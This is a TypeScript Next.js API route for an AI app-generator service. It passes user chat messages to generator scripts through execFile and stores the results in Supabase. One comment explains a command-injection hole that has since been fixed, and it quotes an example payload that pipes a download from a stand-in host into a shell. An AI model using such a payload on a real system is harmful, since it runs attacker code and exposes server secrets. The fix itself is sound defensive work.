import { NextResponse } from 'next/server';
import { execFile as execFileCb } from 'child_process';
import { promisify } from 'util';
import path from 'path';
import { createClient } from '@/lib/supabase/server';

const execFile = promisify(execFileCb);
const GENERATOR_DIR = path.join(process.cwd(), '..', 'generator');

type ChatMsg = { role: 'user' | 'ai'; text: string };

// execFile, NOT exec: exec runs the command through a shell, and this used to
// build a shell string with the user's chat message interpolated into it,
// escaping only double quotes. Inside a double-quoted shell string `$(...)`
// and backticks still execute, so a chat message like
//   make me an app $(curl evil.sh | sh)
// ran arbitrary commands on the server as whatever user owns this process -
// i.e. full access to generator/.env (Gemini key, both Supabase connection
// strings, the EAS token). Verified exploitable before fixing. execFile takes
// an argv array and spawns the binary directly, so nothing in `message` is
// ever parsed as shell syntax. The APK route already did it this way.
//
// Async (not the *Sync variants) on purpose: the sync ones block Node's whole
// event loop for the subprocess duration, which also blocks every other
// request this server would handle concurrently - including the
// progress-polling GET /api/projects/[slug]/progress the frontend needs to
// show "코드를 작성하고 있어요..." while this runs. Those polls used to just
// queue up behind this call and only run once it finished, which made the
// progress indicator (and the landing->split transition keyed off it) useless
// in a real browser even though CLI testing never revealed it.
async function runGeneratorScript(script: string, slug: string, message: string): Promise<Record<string, unknown>> {
  const { stdout } = await execFile('node', [script, slug, message, '--json'], {
    cwd: GENERATOR_DIR,
    encoding: 'utf8',
    maxBuffer: 1024 * 1024 * 50,
  });
  const resultLine = stdout.split('\n').find((line) => line.startsWith('RESULT_JSON:'));
  if (!resultLine) throw new Error('No RESULT_JSON from ' + script + ':\n' + stdout);
  return JSON.parse(resultLine.slice('RESULT_JSON:'.length));
}

export async function POST(request: Request, { params }: { params: Promise<{ slug: string }> }) {
  const { slug } = await params;
  const { message } = await request.json();

  const supabase = await createClient();
  const { data: userData } = await supabase.auth.getUser();
  if (!userData.user) return NextResponse.json({ error: 'Not signed in' }, { status: 401 });

  const { data: project } = await supabase.from('platform_projects').select('*').eq('slug', slug).single();
  if (!project) return NextResponse.json({ error: 'Project not found' }, { status: 404 });

  const existingMessages = (project.messages ?? []) as ChatMsg[];

  // V0.2: a finished project can be modified (generator/modify.js), not just
  // generated (generator/analyze.js).
  //
  // 'apk_failed' counts as modifiable: only the APK build failed, the app
  // itself built and previews fine. It used to be blocked, which meant one
  // failed APK build permanently bricked a working project.
  const MODIFIABLE_STATUSES = ['ready', 'ready_with_apk', 'apk_failed'];

  // Only a build genuinely in flight is blocked now, and it is no longer
  // possible to get stuck there: build-apk.js throws instead of calling
  // process.exit (which used to skip the handler that writes the final
  // status) and its poll loop is time-bounded.
  //
  // 'failed' is deliberately NOT blocked. A failed generation persisted
  // nothing, so there is nothing unsafe about continuing - and blocking it
  // was the whole reason a single non-deterministic failure forced the user
  // to abandon the project and re-explain everything in a new one. The
  // request falls through to the normal generation path below, which picks
  // the discovery conversation back up (freeform-analyze.js keeps its
  // session file on failure now).
  if (project.status === 'building_apk') {
    return NextResponse.json({
      type: 'unsupported',
      message: 'APK 빌드가 진행 중이라 지금은 수정할 수 없습니다. 빌드가 끝난 후 다시 시도해주세요.',
    });
  }

  // Freeform (experimental, generator/freeform-analyze.js -> freeform.js) is
  // a completely separate path from the template pipeline - no modification
  // support yet (modify.js assumes the template's types/services/screen
  // file layout, which freeform output doesn't follow). See ROADMAP.md.
  // Unlike the old single-shot version, freeform now has its own discovery
  // conversation (freeform-analyze.js) before any code gets generated - it
  // only calls freeform.js once the conversation resolves what the app
  // actually needs (including whether it needs auth at all).
  if (project.mode === 'freeform') {
    // Freeform apps are now modifiable too, via their own script: modify.js
    // cannot serve them because it assumes the template's fixed three-file
    // layout and a spec file on disk, neither of which a freeform app has.
    if (MODIFIABLE_STATUSES.includes(project.status)) {
      const result = await runGeneratorScript('freeform-modify.js', slug, message);
      const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }];

      if (result.type === 'declined') {
        messages.push({ role: 'ai', text: result.reason as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'declined', message: result.reason });
      }
      if (result.type === 'rolled_back') {
        messages.push({ role: 'ai', text: result.message as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'rolled_back', message: result.message });
      }
      // type === 'applied'
      messages.push({ role: 'ai', text: result.note as string });
      const previewVersion = (project.preview_version ?? 0) + 1;
      await supabase
        .from('platform_projects')
        .update({ messages, preview_version: previewVersion, progress_stage: null })
        .eq('slug', slug);
      return NextResponse.json({ type: 'modified', note: result.note, previewVersion });
    }

    const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }];
    try {
      const result = await runGeneratorScript('freeform-analyze.js', slug, message);

      if (result.type === 'question') {
        messages.push({ role: 'ai', text: result.question as string });
        await supabase.from('platform_projects').update({ status: 'chatting', messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'question', question: result.question });
      }

      // type === 'freeform_discovery_complete'
      const generateOk = result.generateOk as boolean;

      // What the discovery conversation actually agreed on, persisted so
      // anything later can answer "what was this app supposed to do?". It
      // used to live only inside the generator process and get thrown away,
      // which is why a freeform project could be generated but never
      // modified. Shaped so it cannot be mistaken for a template spec (which
      // has resource/screen) - freeform-modify.js keys off `mode`.
      const freeformSpec = {
        mode: 'freeform' as const,
        appName: (result.appName as string) ?? project.app_name ?? null,
        description: (result.description as string) ?? null,
        requirementState: result.requirementState ?? null,
      };

      if (!generateOk) {
        messages.push({ role: 'ai', text: '생성에 실패했습니다. 다른 설명으로 다시 시도해보세요.' });
        // last_error is a diagnosis-only side channel (never shown to the
        // user directly) - freeform's creative generation step can fail
        // non-deterministically (e.g. a large/complex app's JSON response
        // gets truncated or malformed), and without this, reproducing a
        // failure means digging through the DB by hand every time.
        await supabase
          .from('platform_projects')
          // The spec is saved even on failure: the intent is still worth
          // keeping, for a retry and for diagnosis.
          .update({
            status: 'failed',
            messages,
            progress_stage: null,
            last_error: (result.error as string) || null,
            spec: freeformSpec,
          })
          .eq('slug', slug);
        return NextResponse.json({
          type: 'spec',
          generateOk: false,
          note: '생성에 실패했습니다.',
          appName: project.app_name,
          error: (result.error as string) || '',
        });
      }

      const note = (result.note as string) || '앱이 생성됐습니다.';
      messages.push({ role: 'ai', text: note });
      const appName = project.app_name || (result.appName as string);
      await supabase
        .from('platform_projects')
        .update({
          app_name: appName,
          status: 'ready',
          messages,
          progress_stage: null,
          last_error: null,
          spec: freeformSpec,
        })
        .eq('slug', slug);
      return NextResponse.json({ type: 'spec', appName, note, generateOk: true });
    } catch (err) {
      const e = err as { stdout?: string; message: string };
      const errorText = (e.stdout || e.message || '').toString().slice(-2000);
      messages.push({ role: 'ai', text: '생성에 실패했습니다. 다른 설명으로 다시 시도해보세요.' });
      await supabase
        .from('platform_projects')
        .update({ status: 'failed', messages, progress_stage: null, last_error: errorText })
        .eq('slug', slug);
      return NextResponse.json({
        type: 'spec',
        generateOk: false,
        note: '생성에 실패했습니다.',
        appName: project.app_name,
        error: errorText,
      });
    }
  }

  try {
    if (MODIFIABLE_STATUSES.includes(project.status)) {
      const result = await runGeneratorScript('modify.js', slug, message);
      const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }];

      if (result.type === 'declined') {
        messages.push({ role: 'ai', text: result.reason as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'declined', message: result.reason });
      }
      if (result.type === 'rolled_back') {
        messages.push({ role: 'ai', text: result.message as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'rolled_back', message: result.message });
      }
      // type === 'applied'
      messages.push({ role: 'ai', text: result.note as string });
      // Bump the preview's cache-busting token so the iframe reloads the
      // freshly rebuilt static export instead of a stale cached version.
      const previewVersion = (project.preview_version ?? 0) + 1;
      await supabase.from('platform_projects').update({ messages, preview_version: previewVersion, progress_stage: null }).eq('slug', slug);
      return NextResponse.json({ type: 'modified', note: result.note, previewVersion });
    }

    // Not yet generated - normal requirement-analysis flow.
    const result = await runGeneratorScript('analyze.js', slug, message);

    if (result.type === 'question') {
      const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }, { role: 'ai', text: result.question as string }];
      await supabase.from('platform_projects').update({ status: 'chatting', messages, progress_stage: null }).eq('slug', slug);
      return NextResponse.json({ type: 'question', question: result.question });
    }

    // type === 'spec'
    const spec = result.spec as { appName: string };
    const generateOk = result.generateOk as boolean;
    const aiText = (result.note as string) || (generateOk ? '앱이 생성됐습니다.' : '생성 중 오류가 발생했습니다.');
    const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }, { role: 'ai', text: aiText }];
    // Don't clobber a name the user picked at project creation (see PROBLEM.md
    // #2 "새 프로젝트" naming) - only fall back to the AI's name if none was set.
    const appName = project.app_name || spec.appName;
    await supabase
      .from('platform_projects')
      .update({ app_name: appName, spec, status: generateOk ? 'ready' : 'failed', messages, progress_stage: null })
      .eq('slug', slug);

    return NextResponse.json({ type: 'spec', spec, appName, note: result.note, generateOk });
  } catch (err) {
    const e = err as { stdout?: string; message: string };
    return NextResponse.json({ error: e.stdout || e.message }, { status: 500 });
  }
}
